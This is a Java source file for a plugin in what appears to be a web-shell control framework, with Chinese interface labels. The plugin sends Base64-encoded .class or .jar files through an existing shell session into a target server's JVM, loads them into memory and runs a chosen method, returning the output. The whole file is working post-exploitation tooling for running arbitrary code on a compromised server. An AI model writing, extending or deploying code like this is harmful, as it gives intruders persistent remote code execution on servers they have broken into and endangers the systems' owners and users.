package core.web.plugin.impl;

import core.Encoding;
import core.imp.Payload;
import core.shell.ShellEntity;
import core.web.plugin.WebPlugin;
import core.web.session.ShellSession;
import java.util.Arrays;
import java.util.Base64;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import shells.plugins.java.JarLoader;
import util.http.ReqParameter;

/**
 * Headless Java ClassLoader & JarLoader plugin for dynamic remote class/JAR injection.
 */
public final class ClassLoaderPlugin implements WebPlugin {

    @Override
    public String getId() {
        return "class_loader";
    }

    @Override
    public String getName() {
        return "类与 JAR 内存加载器 (ClassLoader / JarLoader)";
    }

    @Override
    public String getCategory() {
        return "execution";
    }

    @Override
    public String getDescription() {
        return "向目标 JVM 注入自定义 .class 或 .jar 字节码并调用指定方法";
    }

    @Override
    public List<String> getSupportedPayloads() {
        return Collections.singletonList("JavaDynamicPayload");
    }

    @Override
    public List<Map<String, Object>> getSchemaFields() {
        return Arrays.asList(
                WebPlugin.field("action", "操作类型", "select", "run_class", true,
                        Arrays.asList("run_class", "load_jar", "has_class"), null, null),
                WebPlugin.field("className", "完整类名", "text", "plugin.CustomPlugin",
                        false, null, "如 com.example.MyPlugin", null),
                WebPlugin.field("methodName", "调用方法名", "text", "run",
                        false, null, "run_class 模式下调用的方法名", null),
                WebPlugin.field("fileBase64", ".class 或 .jar 文件 Base64", "file_base64", "",
                        false, null, "选择 .class (run_class) 或 .jar (load_jar)", null)
        );
    }

    private static final java.util.Set<String> RESERVED_CLASS_NAMES = new java.util.HashSet<String>(Arrays.asList(
            "plugin.EvalCode", "plugin.JarLoader", "Run", "ExecuteAssembly.Run",
            "VirtualPathProviderManage.Run", "RouteManage.Run"));

    @Override
    public Map<String, Object> execute(ShellSession session, Map<String, Object> params) throws Exception {
        ShellEntity sh = session.ensureInitialized();
        Payload pl = sh.getPayloadModule();
        Encoding enc = Encoding.getEncoding(sh);
        String action = params.get("action") == null ? "run_class" : String.valueOf(params.get("action"));
        String className = params.get("className") == null ? "" : String.valueOf(params.get("className")).trim();
        String methodName = params.get("methodName") == null ? "run" : String.valueOf(params.get("methodName")).trim();
        String b64 = params.get("fileBase64") == null ? "" : String.valueOf(params.get("fileBase64")).trim();

        Map<String, Object> out = new LinkedHashMap<String, Object>();
        if ("load_jar".equalsIgnoreCase(action)) {
            if (b64.isEmpty()) throw new IllegalArgumentException("fileBase64 (.jar) is required");
            byte[] jarBytes = Base64.getDecoder().decode(b64);
            JarLoader jl = new JarLoader();
            jl.init(sh);
            boolean ok = jl.loadJar(jarBytes);
            out.put("loaded", ok);
            out.put("output", ok ? ("JAR loaded (" + jarBytes.length + " bytes)") : "loadJar failed");
            return out;
        }
        if ("has_class".equalsIgnoreCase(action)) {
            if (className.isEmpty()) throw new IllegalArgumentException("className is required");
            JarLoader jl = new JarLoader();
            jl.init(sh);
            boolean has = jl.hasClass(className);
            out.put("exists", has);
            out.put("output", className + " -> " + (has ? "LOADED" : "NOT FOUND"));
            return out;
        }

        // run_class
        if (className.isEmpty()) throw new IllegalArgumentException("className is required");
        if (RESERVED_CLASS_NAMES.contains(className)) {
            throw new IllegalArgumentException("Reserved class name is not allowed: " + className);
        }
        if (!b64.isEmpty()) {
            byte[] clsBytes = Base64.getDecoder().decode(b64);
            if (!session.ensureIncluded(className, clsBytes)) {
                throw new IllegalStateException("Failed to include class: " + className);
            }
        }
        ReqParameter rp = new ReqParameter();
        byte[] ret = pl.evalFunc(className, methodName.isEmpty() ? "run" : methodName, rp);
        out.put("output", ret == null ? "" : enc.Decoding(ret));
        return out;
    }
}
